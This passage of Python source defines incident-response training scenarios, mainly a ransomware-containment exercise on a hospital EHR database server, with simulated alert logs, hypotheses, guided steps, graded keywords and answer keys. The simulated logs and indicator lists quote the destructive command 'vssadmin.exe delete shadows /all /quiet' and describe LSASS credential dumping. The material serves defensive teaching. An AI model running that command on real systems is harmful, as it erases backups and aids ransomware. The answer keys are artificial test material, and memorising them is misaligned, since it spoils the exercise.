        critical_evidence_ids=["ART-DNS-01", "ART-DNS-02", "ART-DNS-03"],
        required_containment_actions=[
            "Network-isolate endpoint 192.168.10.45 via NAC/switch VLAN isolation",
            "Block outbound UDP and TCP port 53 traffic from all internal subnets to 203.0.113.53 and all unauthorized external DNS servers",
            "Configure DNS Response Policy Zone (RPZ) or sinkhole on enterprise DNS resolvers for *.data-exfil.net",
            "Acquire volatile memory image and disk triage from 192.168.10.45 to identify the tunneling process/agent",
        ],
        required_defensive_recommendations=[
            "Enforce strict egress firewall policy allowing only designated enterprise recursive DNS servers to initiate outbound port 53 connections",
            "Implement Protective DNS (PDNS) inspection capable of detecting algorithmic high-entropy subdomain queries, oversized request lengths, and anomalous TXT record rates",
            "Deploy Endpoint Detection and Response (EDR) to detect unauthorized raw socket creation and automated data staging scripts",
            "Enforce Data Loss Prevention (DLP) file-access monitoring on sensitive directories containing customer databases and password files",
        ],
        unsupported_assumptions=[
            "Attacker used Tor hidden services (evidence shows DNS tunneling over UDP 53)",
            "The data was sent over encrypted HTTPS (evidence specifically demonstrates plain DNS TXT records)",
        ],
    ),
)


# ==============================================================================
# SCENARIO 6: Incident Response & Containment Decision-Making
# ==============================================================================
SCENARIO_CONTAINMENT = InvestigationScenario(
    id="scenario_incident_containment",
    title="Investigation: Fast-Moving Lateral Ransomware & Containment Decision",
    difficulty="advanced",
    estimated_duration_minutes=35,
    category="incident_response",
    brief=(
        "At 02:40 AM, the EDR system raised critical alerts on the core Electronic Health Records (EHR) database server "
        "`ehr-db-01` (10.0.1.5). The alert stream shows unauthorized lateral movement from a compromised staging server (10.0.1.20) "
        "via PsExec, memory injection into `lsass.exe`, and invocation of `vssadmin.exe delete shadows /all /quiet`. "
        "The on-call junior analyst suggests immediately pulling the physical power cord. "
        "You must evaluate the trade-offs between pulling power vs. network isolation vs. process termination, formulate the "
        "evidence-backed containment decision, preserve volatile forensic evidence, and manage business continuity."
    ),
    learning_objectives=[
        "Evaluate the critical trade-offs between hard power-off and network-level host isolation",
        "Recognize pre-ransomware staging behaviors (shadow copy deletion, LSASS injection, PsExec)",
        "Prioritize the Order of Volatility in live system triage",
        "Formulate an incident response containment plan balancing containment speed with evidence preservation",
    ],
    artifacts=[
        EvidenceArtifact(
            id="ART-IR-01",
            title="SIEM / EDR High-Priority Alert Stream",
            artifact_type="log",
            source="CrowdStrike / Defender for Endpoint Alert Log",
            timestamp_hint="2026-11-14T02:40:12Z - 02:42:05Z",
            description="Real-time alert stream on ehr-db-01 (10.0.1.5).",
            key_indicators=["10.0.1.20", "PsExec", "vssadmin delete shadows", "lsass.exe injection"],
            content=(
                f"{SAFETY_WATERMARK}"
                "02:40:12 [ALERT-CRIT] Lateral Movement: PsExec service creation (PSEXESVC) from 10.0.1.20 targeting ehr-db-01 (10.0.1.5).\n"
                "02:40:45 [ALERT-CRIT] Credential Dumping: Suspicious memory access / handle to lsass.exe by C:\\Windows\\Temp\\psexec_agent.exe (PID 6104).\n"
                "02:41:20 [ALERT-CRIT] Ransomware Inhibit System Recovery: Process executed: 'vssadmin.exe delete shadows /all /quiet' (PID 6220).\n"
                "02:41:55 [ALERT-WARN] Staging: Mass directory traversal and file enumeration observed in D:\\EHR_Database_Files\\.\n"
                "02:42:05 [STATUS] Host is currently accessible via hypervisor management console and active network connection.\n"
            ),
        ),
        EvidenceArtifact(
            id="ART-IR-02",
            title="System Architecture & Business Criticality Assessment Sheet",
            artifact_type="file_content",
            source="Enterprise Architecture & Disaster Recovery Matrix",
            timestamp_hint="Document Version: 2026.4",
            description="Operational constraints and forensic preservation guidelines for ehr-db-01.",
            key_indicators=["EHR Patient Database", "In-memory BitLocker / DB keys", "Corrupt database if hard power-off"],
            content=(
                f"{SAFETY_WATERMARK}"
                "System Name: ehr-db-01 (Cluster Node A)\n"
                "Data Tier: Tier 1 - Life Safety & Healthcare Patient Records (PostgreSQL / MSSQL Enterprise)\n"
                "Critical Constraints:\n"
                "1. HARD POWER-OFF RISK: Unscheduled power termination during active write transactions risks dirty-write database corruption.\n"
                "2. VOLATILE MEMORY VALUE: Ransomware encryption keys, memory-injected payloads, and credential access tokens reside exclusively in RAM.\n"
                "3. NETWORK ISOLATION CAPABILITY: Hypervisor virtual switch supports instantaneous programmatic network isolation (retaining management console access).\n"
            ),
        ),
        EvidenceArtifact(
            id="ART-IR-03",
            title="Junior Analyst Proposed Action Ticket (#INC-8491)",
            artifact_type="file_content",
            source="ServiceNow Emergency Incident Draft",
            timestamp_hint="2026-11-14T02:43:00Z",
            description="Action proposal submitted by on-call junior analyst.",
            key_indicators=["Pull power plug immediately", "Hard reboot", "Wipe disk"],
            content=(
                f"{SAFETY_WATERMARK}"
                "Incident Ticket INC-8491 - Proposed Resolution:\n"
                "Analyst Recommendation: 'I recommend immediate emergency hard power-off (pull the power plug / force-kill virtual machine) "
                "to stop ransomware from encrypting files right now. We can reinstall Windows from scratch tomorrow.'\n"
            ),
        ),
    ],
    hypotheses=[
        HypothesisOption(
            id="H1",
            statement="Active lateral movement and pre-ransomware staging in progress; host must be network-isolated immediately to halt propagation while preserving volatile memory and database integrity.",
            is_valid_root_cause=True,
            plausibility_rationale="Supported by PsExec alert, shadow deletion, and business architecture sheet requiring memory and DB transaction preservation.",
            refutation_or_proof="Proven by ART-IR-01 (vssadmin and PsExec alerts) and ART-IR-02 (disaster matrix showing RAM importance and dirty-write risk).",
            required_evidence_ids=["ART-IR-01", "ART-IR-02"],
        ),
        HypothesisOption(
            id="H2",
            statement="Routine automated IT backup script performing maintenance and clearing old snapshots.",
            is_valid_root_cause=False,
            plausibility_rationale="Backup software sometimes interacts with volume shadow copies.",
            refutation_or_proof="Refuted by ART-IR-01: 'vssadmin delete shadows /all /quiet' coupled with PsExec and LSASS credential dumping from staging server 10.0.1.20 is adversary behavior, not an authorized backup.",
            required_evidence_ids=["ART-IR-01"],
        ),
        HypothesisOption(
            id="H3",
            statement="Benign vulnerability scan generating harmless simulated alert signatures.",
            is_valid_root_cause=False,
            plausibility_rationale="Security scanners test for PsExec access.",
            refutation_or_proof="Refuted by ART-IR-01: active execution of vssadmin shadow deletion and mass file traversal is destructive adversary preparation, not non-intrusive scanning.",
            required_evidence_ids=["ART-IR-01"],
        ),
    ],
    guided_steps=[
        GuidedStep(
            step_id="triage",
            order=1,
            title="Threat Assessment & Staging Detection",
            prompt="Analyze ART-IR-01. What specific actions by the attacker indicate that this is pre-ransomware staging rather than a normal admin task?",
            objective="Identify signature pre-ransomware behaviors: shadow deletion, LSASS injection, and PsExec lateral movement.",
            simplification_levels=[
                "Analogy: The intruder disabled the emergency fire sprinklers (deleted shadow copies) and stole the master keys from the desk (LSASS dump).",
                "Decomposition: 1. Lateral movement via PsExec from 10.0.1.20. 2. Credential dumping targeting lsass.exe. 3. vssadmin delete shadows /all /quiet to eliminate backups.",
                "Minimal: Pre-ransomware indicators: PsExec lateral movement, LSASS memory injection, and deleting shadow copies with vssadmin.",
            ],
            guiding_hints=[
                "Why do attackers run `vssadmin delete shadows /all /quiet` before encrypting?",
                "What process did `psexec_agent.exe` inject into?",
            ],
            required_evidence_ids=["ART-IR-01"],
            accepted_findings_keywords=["vssadmin", "delete shadows", "lsass", "psexec", "lateral movement", "ransomware", "staging"],
            unsupported_claims_warning=["Claiming files are already 100% encrypted without evidence"],
        ),
        GuidedStep(
            step_id="evidence_analysis",
            order=2,
            title="Containment Trade-Off Analysis",
            prompt="Review the junior analyst's proposal in ART-IR-03 and the operational matrix in ART-IR-02. Why is pulling the physical power cord a critical mistake in this specific environment?",
            objective="Evaluate the dangers of pulling power: database corruption and loss of volatile cryptographic evidence.",
            simplification_levels=[
                "Analogy: Yanking the power is like cutting the brakes on a moving car: you stop the engine, but you crash the vehicle and destroy the black box recorder.",
                "Decomposition: 1. Pulling power causes dirty-write database corruption in tier-1 patient records. 2. Pulling power destroys volatile RAM where encryption keys and injected malware reside.",
                "Minimal: Pulling power risks corrupting patient database files and permanently destroys volatile RAM evidence, encryption keys, and process state.",
            ],
            guiding_hints=[
                "What does ART-IR-02 say about dirty-write database corruption?",
                "What happens to the contents of RAM (volatile memory) when power is severed?",
            ],
            required_evidence_ids=["ART-IR-02", "ART-IR-03"],
            accepted_findings_keywords=["corruption", "database", "volatile", "ram", "memory", "encryption keys", "dirty-write"],
            unsupported_claims_warning=["Agreeing that pulling power is the best practice for all ransomware incidents"],
        ),
        GuidedStep(
            step_id="hypothesis_eval",
            order=3,
            title="Hypothesis Selection & Containment Strategy",
            prompt="Select the valid hypothesis (H1, H2, or H3). What containment approach balances rapid adversary isolation with evidence and operational preservation?",
            objective="Validate H1 and advocate network-level host isolation over power-off.",
            simplification_levels=[
                "Analogy: Put the room in quarantine (network isolation), don't burn the house down (hard power-off).",
                "Decomposition: H1 is correct. Network-level isolation cuts lateral spread and C2 communication instantly while keeping power on to dump RAM and safely shut down database.",
                "Minimal: H1 is correct. Network-level isolation halts malware spread immediately without corrupting database or losing RAM.",
            ],
            guiding_hints=["Cite ART-IR-01 and ART-IR-02 to support network isolation over power pull."],
            required_evidence_ids=["ART-IR-01", "ART-IR-02"],
            accepted_findings_keywords=["H1", "network isolation", "quarantine", "preserve", "ram"],
            unsupported_claims_warning=["Suggesting paying the ransom before attempting any containment"],
        ),
        GuidedStep(
            step_id="containment",
            order=4,
            title="Executing the Optimal Containment Plan",
            prompt="What is the exact step-by-step order of operations to contain ehr-db-01 safely and effectively?",
            objective="Establish proper containment order: network isolate -> suspend ransomware PID -> acquire RAM -> quiesce DB.",
            simplification_levels=[
                "Analogy: 1. Disconnect the network cable. 2. Pause the bad process. 3. Take a snapshot of memory. 4. Safely save the database work.",
                "Decomposition: 1. Network-isolate host via hypervisor. 2. Suspend/terminate rogue process (PID 6104 / 6220). 3. Capture volatile memory dump. 4. Gracefully quiesce database service.",
                "Minimal: 1. Network isolate host. 2. Terminate rogue process PID 6104. 3. Dump RAM. 4. Gracefully save and stop database service. 5. Isolate source host 10.0.1.20.",
            ],
            guiding_hints=[
                "What should happen first: isolate from network or dump RAM?",
                "Don't forget the originating host: 10.0.1.20 must also be contained!",
            ],
            required_evidence_ids=["ART-IR-01", "ART-IR-02"],
            accepted_findings_keywords=["network isolate", "suspend", "kill", "memory dump", "ram", "quiesce", "10.0.1.20"],
            unsupported_claims_warning=["Leaving the network connected while dumping 64GB of RAM"],
        ),
        GuidedStep(
            step_id="recommendations",
            order=5,
            title="Strategic Prevention & Lateral Defense",
            prompt="What strategic security controls will prevent future lateral movement via PsExec and protect volume shadow copies from deletion?",
            objective="Recommend defensive controls: restrict SMB lateral movement, disable PsExec, protect shadow copies, and enforce LAPS.",
            simplification_levels=[
                "Analogy: Lock interior doors so keys from one room don't open the next, and make backups untouchable from the server itself.",
                "Decomposition: 1. Enforce Windows LAPS (Local Admin Password Solution) to eliminate shared credentials. 2. Block inbound SMB (port 445) between workstations and servers. 3. Immutable offline/cloud backups.",
                "Minimal: Deploy LAPS, restrict SMB port 445 laterally, restrict vssadmin access via AppLocker, implement immutable air-gapped backups.",
            ],
            guiding_hints=[
                "How does Microsoft LAPS prevent PsExec lateral movement?",
                "What makes backups immune to `vssadmin delete shadows`?",
            ],
            required_evidence_ids=["ART-IR-01", "ART-IR-02"],
            accepted_findings_keywords=["laps", "smb", "445", "immutable", "backups", "applocker", "lateral"],
            unsupported_claims_warning=["Suggesting antivirus alone is sufficient without network segmentation"],
        ),
    ],
    answer_key=ScenarioAnswerKey(
        primary_root_cause="Active lateral movement and pre-ransomware staging from compromised staging host 10.0.1.20 to Tier-1 EHR database server 10.0.1.5 via PsExec, attempting LSASS credential dumping and shadow copy deletion.",
        attack_vector="Compromised administrative credentials utilized via SMB/PsExec service creation; invocation of administrative recovery inhibitors.",
        compromised_entities=["staging host (10.0.1.20)", "ehr-db-01 (10.0.1.5)", "local admin credentials"],
        indicators_of_compromise=[
            "10.0.1.20 (Compromised Staging Server Pivot)",
            "PSEXESVC (PsExec Remote Execution Service)",
            "C:\\Windows\\Temp\\psexec_agent.exe (PID 6104)",
            "vssadmin.exe delete shadows /all /quiet (Recovery Inhibitor)",
        ],
        correct_hypotheses=["H1"],
        invalid_hypotheses=["H2", "H3"],
        critical_evidence_ids=["ART-IR-01", "ART-IR-02", "ART-IR-03"],
        required_containment_actions=[
            "Perform immediate network-level isolation of ehr-db-01 (10.0.1.5) and staging server (10.0.1.20) at hypervisor/switch level",
            "Do NOT perform immediate hard power-off to protect active database transactions from corruption and preserve volatile RAM",
            "Suspend or terminate rogue process C:\\Windows\\Temp\\psexec_agent.exe (PID 6104)",
            "Capture live volatile memory image (RAM) for key extraction and process forensics",
            "Perform graceful, orderly shutdown or quiesce of database service to secure patient records",
        ],
        required_defensive_recommendations=[
            "Deploy Microsoft Local Administrator Password Solution (LAPS) to prevent shared local administrator credentials",
            "Implement internal network segmentation blocking lateral SMB (port 445) and RPC traffic between non-domain-controller hosts",
            "Deploy immutable, air-gapped or write-once-read-many (WORM) offline backups that cannot be purged via local vssadmin commands",
            "Enable EDR tamper protection and aggressive behavioral blocking on shadow copy deletion commands",
            "Enforce Privileged Access Management (PAM) with tier-separated administrative credentials",
        ],
        unsupported_assumptions=[
            "The database is already irrecoverably encrypted (logs only show staging and shadow deletion commands)",
            "Pulling the power cord has zero operational risk (directly contradicts Tier-1 database disaster sheet)",
        ],
    ),
)


# Global scenario registry
SCENARIO_CATALOG: Dict[str, InvestigationScenario] = {
    SCENARIO_SSH.id: SCENARIO_SSH,
    SCENARIO_PHISHING.id: SCENARIO_PHISHING,
    SCENARIO_WEB.id: SCENARIO_WEB,
    SCENARIO_PERSISTENCE.id: SCENARIO_PERSISTENCE,
    SCENARIO_DNS.id: SCENARIO_DNS,
    SCENARIO_CONTAINMENT.id: SCENARIO_CONTAINMENT,
}


def get_all_scenarios() -> List[InvestigationScenario]:
    """Return all available investigation scenarios."""
    return list(SCENARIO_CATALOG.values())


def get_scenario(scenario_id: str) -> Optional[InvestigationScenario]:
    """Retrieve a specific scenario by identifier."""
    return SCENARIO_CATALOG.get(scenario_id)


def validate_scenario_integrity() -> Dict[str, Any]:
    """Validate scenario library consistency, safety banners, and rubric rules."""
    errors = []
    total = len(SCENARIO_CATALOG)

    if total < 6:
        errors.append(f"Expected at least 6 scenarios, found {total}")

    for s_id, s in SCENARIO_CATALOG.items():
        if not s.artifacts:
            errors.append(f"Scenario '{s_id}' has no artifacts")
        for art in s.artifacts:
            if SAFETY_WATERMARK.strip() not in art.content:
                errors.append(f"Artifact '{art.id}' in '{s_id}' missing safety watermark")

        if len(s.hypotheses) < 3:
            errors.append(f"Scenario '{s_id}' must have at least 3 hypotheses (found {len(s.hypotheses)})")

        has_valid_h = any(h.is_valid_root_cause for h in s.hypotheses)
        if not has_valid_h:
            errors.append(f"Scenario '{s_id}' missing a valid primary root cause hypothesis")

        if not s.guided_steps:
            errors.append(f"Scenario '{s_id}' has no guided steps")

        for step in s.guided_steps:
            if not step.simplification_levels or len(step.simplification_levels) < 3:
                errors.append(f"Step '{step.step_id}' in '{s_id}' missing 3-tier simplification ladder")

    return {
        "valid": len(errors) == 0,
        "total_scenarios": total,
        "errors": errors,
    }
